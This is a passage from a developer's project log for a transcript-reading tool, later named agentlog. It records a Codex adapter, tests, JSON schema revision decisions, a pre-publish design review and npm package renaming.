   client: a ref equal to an issued one stripped of seal and grease is one built from an
   issued ref's parts, which rule 10 already forbids.
8. **`--json` documents have no failure shape, and their refs and tokens no defined life.
   Later.**
9. **Two descriptions contradicted each other on whether a refusal changes anything.
   Accepted.** A refusal claims nothing and changes no infrastructure and no working spec;
   on the way the ledger may record an `in_doubt` head as `unknown` (`HeadStatus`,
   `ExecuteRefused`, `RefusalCode`).
10. **The order of pipelined requests was unsaid. Accepted as text.** Rule 20 says what the
    server and the per-stack lane do: requests are read in order and answered in any order;
    executes that name one stack run in the order read, because everything before the lane
    in `execute()` is synchronous; a change while another is running or queued is
    `owned_elsewhere` at once; `infra.status` is not in the lane and reads the stack as it
    stands.
11. **Framing left three cases to the parser. Accepted, in the code.** A line with one
    member name twice in an object, at any depth and compared as decoded, ends the
    connection (`repeatedMemberName` in `serve.ts`, one pass, run only on lines that
    parsed); so does a string id with a lone surrogate, which would otherwise have been
    echoed as U+FFFD. "Digits only" is now "an optional minus sign and digits, never a
    fraction or an exponent", with `-0` written `0`, which is what `JSON.stringify` already
    did. Two new fault transcripts carry both cases to the Python kit, which replays them
    unchanged: it only sends the text.
12. **A newer client could misread an older server's experimental shape. Later.**
13. **`pidStart` could not do what it said. Accepted.** Comparable only with another
    hello's, and no licence to signal `pid`.
14. **`cliArgv` was ambiguous. Accepted as text.** Element 0 is `ae`, and the confirmation
    is the same argv with `--confirm <token>` appended, as `packages/cli/src/infra.ts`
    prints it.
15. **Read semantics left to the implementation. Later.**
16. **Two gaps in `compat.ts`. Accepted.** A member of a union is now compared with its
    match, so a description beside its `$ref` is frozen like any other; and a new property
    anywhere under `ActionRef`, an `Op*` or a `Target*` definition is a break unless its
    pointer is in `REVIEWED_REF_ADDITIONS` (empty today).

The 11 mutants of these fixes were each run and each failed a test.

Next: a `cockpit-svc` provider behind the same `InfraProvider` seam, which needs a read-only
plan verb in `cockpit-svc` first.

**Release order (Nathan, 2026-11-29).** Nothing is released yet: no remote, no tag, and the
packages are private. The licence is Apache-2.0, for its patent grant. The Codex adapter
(item 1 below) comes before any release. Publishing locks revision 1 for good, and a second
harness is the cheapest test of whether the contract is shaped like Claude Code while it can
still change. After it: a public repo, npm packages under `@agentic-sdk`, and the tag.

1. ~~Ship `core/fold/codex.ts` + `node/codex/adapter.ts`~~ (slice 6, below: `ordinal === 0`,
   dual-stream `call_id` dedupe). `node/codex/owner.ts`, the observational `lsof`/IPC probe,
   waits with the write paths.
2. ~~Add `ae serve --stdio` NDJSON child~~ (slice 2) + ~~published JSON Schema for
   `"schema": "agentic/1"`~~ (slice 3, frozen at revision 1).
3. Execute **Deletion Ledger M1** (Black Box `BashBlock.tsx` / `bash.ts` + `herdr-phone`
   `toolDetail`) and **M2** (Herdr `sheaf/commands-parse.mjs` + `commands-feed.mjs`).
4. Ship `node/herdr/{bind,attention,send}.ts` (time-ranged `Binding`, per-session append-only
   attention logs, CAS compare-and-send with content-hash receipt).

**Slice 6 (2026-11-29, uncommitted on `master`): the Codex adapter, the second harness.**
`core/fold/codex.ts`, `node/codex/adapter.ts` and the `TranscriptSource` seam, as §4.2 says.
`ae sessions`, `commands`, `copy-cmd`, `copy-out`, `explain` and `doctor`, and the read methods
of `ae serve --stdio`, read Codex threads with no change to the schema, the wire or a single
frozen sentence. What a Codex thread says that revision 1 has no promised place for is the
real result of the slice, and it is listed here for the decision on revision 1:

- A fork's lineage. `LineageFork` is experimental, so a `codex fork` goes out as `root`, and a
  subagent thread, which begins as a copy of its parent's history, can say it is a subagent and
  not that it is also a fork (no `inheritedThroughItemId`).
- File changes. Nothing in the contract carries an artifact or a file change; Codex records
  every edit exactly (`FileChange`), and the read verbs cannot serve it. Claude's edits are in
  the same place.
- Token counts. `TokenUsage` does not say whether `inputTokens` includes cached input (Codex's
  does, Claude's does not; the fold reports Claude's way) or whether `reasoningTokens` is part
  of `outputTokens` (in Codex it is).
- A thread's name. `TitleSource` has `custom` and `ai`, and Codex's index does not say which a
  name is; it goes out as `ai`.
- The shell. `CommandView` has no field for the argv a command ran as, so the wire cannot say
  that `ls` was `/bin/zsh -lc ls`; the argv is in the fold's `raw.argv` only.
- The thread group. Codex's `session_id`, shared by a thread and every subagent thread under
  it, has no field.
- `sessions` cannot be asked for one harness over the wire (`--harness` is CLI-only; a param is
  an addition).

Tests: `core/test/codex-fold.test.mjs` (one fixture per normalization, snapshot/restore at
every cut), `node/test/codex-adapter.test.mjs` (chunk-split invariance under ten schedules on
every fixture, a multibyte prompt, a torn last line, resolution, the symlink refusal, outputs,
the cursor cache), `node/test/codex-real.test.mjs` (every real rollout, a sample of compressed
ones, random chunkings; skipped without `~/.codex/sessions`) and `cli/test/codex-cli.test.mjs`
(the verbs and the wire on a Codex root, and on one root holding both harnesses). Four mutants
(`pnpm mutants codex`): the client's record losing to a later model-side output, identity from
any `session_meta`, commentary taken for the last answer, and injected user text taken for a
prompt. Each was applied by hand, its test file failed, and the source was restored byte for
byte; `pnpm mutants` itself needs a clean tree.

Not done, and known:

- The optional SQLite index (`~/.codex/state_*.sqlite`): discovery is rollout-only, the stated
  fallback, and lists 260 threads in about a tenth of a second.
- `owner.ts` (the `flock` and IPC probe) and every write path (send, steer, resume, fork):
  experimental in the contract and kept off the wire.
- Compressed rollouts (`*.jsonl.zst`, 4,659 here, every thread before 2026-11-22) are not
  listed or loaded. Node 24 can decompress them, but a cursor and a `BlobRef` are byte offsets
  into the file on disk, so they need their own tail and blob path; the real-data test does
  fold a sample of them in memory. `~/.codex/archived_sessions` (637 files) is compressed the
  same way and waits with them.
- A compressed rollout whose first line is a `session_meta` at an ordinal above 0 (2 of a
  1-in-5 sample; the thread's history is paginated) would have no identity from the fold.
- A `codex fork` made without `subagent_history_start_ordinal` says nothing about where its
  copied history ends, so its copied turns, commands and usage count as its own.
- A legacy command that went to the background and was later finished through `write_stdin` is
  shown as backgrounded `ok`; the later output is not linked to it.
- Subagent threads are loaded one level down (`--subagents`); a subagent's own subagents are
  sessions in their own right, not loaded with the top one.
- `patch_apply_end`, `item_started`, `local_shell_call` and the `shell` function were seen in no
  rollout read and are not folded; they would show in `ae doctor` as unknown.

**The revision 1 call (Nathan, 2026-11-29).** Of the gaps above, what has to be settled before
publishing is what a field means. A description is frozen with the rest, and one that was not
on a node stays off it, so a meaning left unsaid can later only be narrowed by a rule. A new
`TitleSource` value (an open enum) and dropping `LineageFork`'s experimental mark are additions
a later revision may make. So revision 1 gets the descriptions and the `harness` param, and the
rest waits for revision 1.1: fork lineage for Codex, a name origin for Codex titles, a
subagent's `inheritedThroughItemId`, file changes and an item read, `CommandView` argv, and the
thread group.

The audit went over every one of the 101 nodes that had no description, against both folds.
73 now say what they mean: token counts (`inputTokens` holds neither cache reads nor cache
writes, and `reasoningTokens` is part of `outputTokens`), activity and turns, output units
(UTF-16 code units, as the harness recorded them) and previews, durations, exit codes, infra
counts and sequences, and doctor's verdict, which is a sum and says so. `SessionsParams` takes
`harness`, and `sessions` and `doctor --recent` rank by last activity whatever the number of
harnesses (`doctor` with one harness used to take files by mtime).

Three bugs it found are fixed, each with a test and a mutant: a Codex command whose status the
fold does not know settled as `ok` (now `unresolved`, or `failed` on a failing exit code); a
detail preview of output that held escapes was never `complete`, because the cleaned preview
was held against units counted before cleaning; and a plan's summary counted Terraform outputs,
which Terraform's own summary does not (`InfraChange.output` marks them).

Said in the descriptions, not changed:

- Codex never settles a command as `interrupted`: a command of an aborted turn is `unresolved`.
- Claude records an exit code only for a failed command, so `exitCode` is null on an ok Claude
  command and 0 on an ok Codex one.
- `durationMs` is Codex's own measure where its client records one, and otherwise the gap
  between the call and the result rows, which counts a wait for approval.
- A Terraform `forget` is shown and counted as a delete, and listed as irreversible.

Known, not fixed:

- A Claude row over 256 KiB is read by a cheaper path: its units are lengths of the escaped
  JSON, and it has no `hasAnsi`, no denial and no exit code.
- `persistedOutputSize`, the size Claude gives for output it moved to a side file, may count
  bytes where everything else counts UTF-16 code units.
- `stdoutPreview` and `stderrPreview` never come from `explain`, which reads the merged stream.

**The pre-publish red-team (2026-11-29).** One stateless read (`ask-logos --mode redteam`) of
the README, the contract README, the schema and the manifests, asking what publishing would
lock in. Its verdict: the wire is ready, and the release was not. Fixed before publishing:

- Not known is null, not a value: `PhaseRunning.background` is null where the harness does not
  say (Codex never does), and `DoctorFile.path` and `sizeBytes` are nullable as
  `SessionListItem`'s already were, so a harness without transcript files can be checked.
- The contract no longer names the reference binary: `EffectInvoke.cliArgv` starts with the
  program the server names for its own command line.
- The profile line on `...Units` allows a description to say otherwise, and `mergedUnits` says
  a side file's size may be bytes.
- `SessionsParams.harness` says which unknown value lists none (a known harness this server
  does not read) and which is `bad_params` (anything else).
- A prefix that matches several sessions or commands "names none" rather than being frozen as
  `not_found`, so a later revision may give ambiguity a code of its own (`WireErrorCode` is
  open).
- Infra descriptions are provider-neutral, with Terraform as the example; rule references say
  rules count from 0; the root description no longer names an implementation.
- A hook's exit code is `native`: the hook reports it as a field.
- The manifests export `default`, not `import`, so `require()` works on Node 24, and drop the
  `json-rpc` keyword (a `jsonrpc` member ends a connection).

Not taken, and why:

- Marking every infra shape experimental. `ae` produces no experimental shape, so it would take
  `ae infra` off the wire. The descriptions are neutral instead.
- Nullable `InfraPlan.specPath` and `InfraStackRecord.specRoot`. The authority restores a spec
  directory and refuses on `spec_dirty`; a provider with no spec on disk is not one it can
  drive.
- Removing known values nothing produces yet (`antigravity`, `raw`/`diff`/`image`, unused
  action ids and refusal codes). They are open enums, a reader already maps them, and
  `SessionUri` does not spell harnesses out.

For Nathan before publishing, not code: whether `agent://` and `urn:agentic-sdk:` are the
names to freeze, that the `@agentic-sdk` npm scope is his, which GitHub owner the repo lives
under, and whether 0.1.0 goes out from CI with provenance (a version published without it
never gains it). Publish with pnpm: `npm publish` would ship `workspace:*` as written.

**Scope (2026-11-29).** The `@agentic-sdk` npm scope is not his: another user owns it and has
published `@agentic-sdk/sdk`. Nathan picked his user scope: the packages are
`@nathanmauro/agentlog-core`, `-node` and `-cli`. The first v0.1.0 release run was cancelled
during the build, before any publish step, so nothing went out under the old names.

**Name (2026-11-29, after 0.1.0 shipped).** Nathan renamed the project to agentlog: "SDK"
misnamed a transcript reader, and Logos ranked agentlog first. 0.1.1 publishes the CLI as
`@nathanmauro/agentlog` and the libraries as `@nathanmauro/agentlog-core` and `-node`; npm
refused the bare `agentlog` as too close to `agent-log`. The repo became
nathanmauro/agentlog, and the 0.1.0 `@nathanmauro/agentic-sdk-*` packages are deprecated.
`urn:agentic-sdk:` stays: schema ids are opaque, and changing them would churn the contract.

Digest sha256:d9114f2b.
